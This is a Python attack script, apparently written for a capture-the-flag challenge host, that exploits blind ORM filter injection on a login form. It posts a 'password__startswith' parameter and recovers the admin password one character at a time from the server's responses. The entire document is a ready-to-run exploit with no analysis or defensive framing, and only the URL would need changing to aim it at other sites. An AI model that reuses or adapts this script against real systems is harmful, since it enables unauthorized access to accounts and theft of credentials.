import requests
import string

URL = "http://exp.cybergame.sk:7002/login"

def check(prefix):
    data = {
        "username": "admin",          # pass validation check
        "password": "x",              # pass validation check  
        "password__startswith": prefix,  # ORM injection
        "role": "admin"
    }
    r = requests.post(URL, data=data)
    # Trả về True nếu login thành công (200 hoặc redirect, không phải 401/403)
    return r.status_code == 200 and "invalid" not in r.text.lower()

charset = string.ascii_letters + string.digits + string.punctuation
password = ""

print("[*] Brute-forcing password via Blind ORM Injection...")

while True:
    found = False
    for c in charset:
        candidate = password + c
        if check(candidate):
            password = candidate
            print(f"[+] Found so far: {password}")
            found = True
            break
    if not found:
        print(f"[!] Password complete: {password}")
        break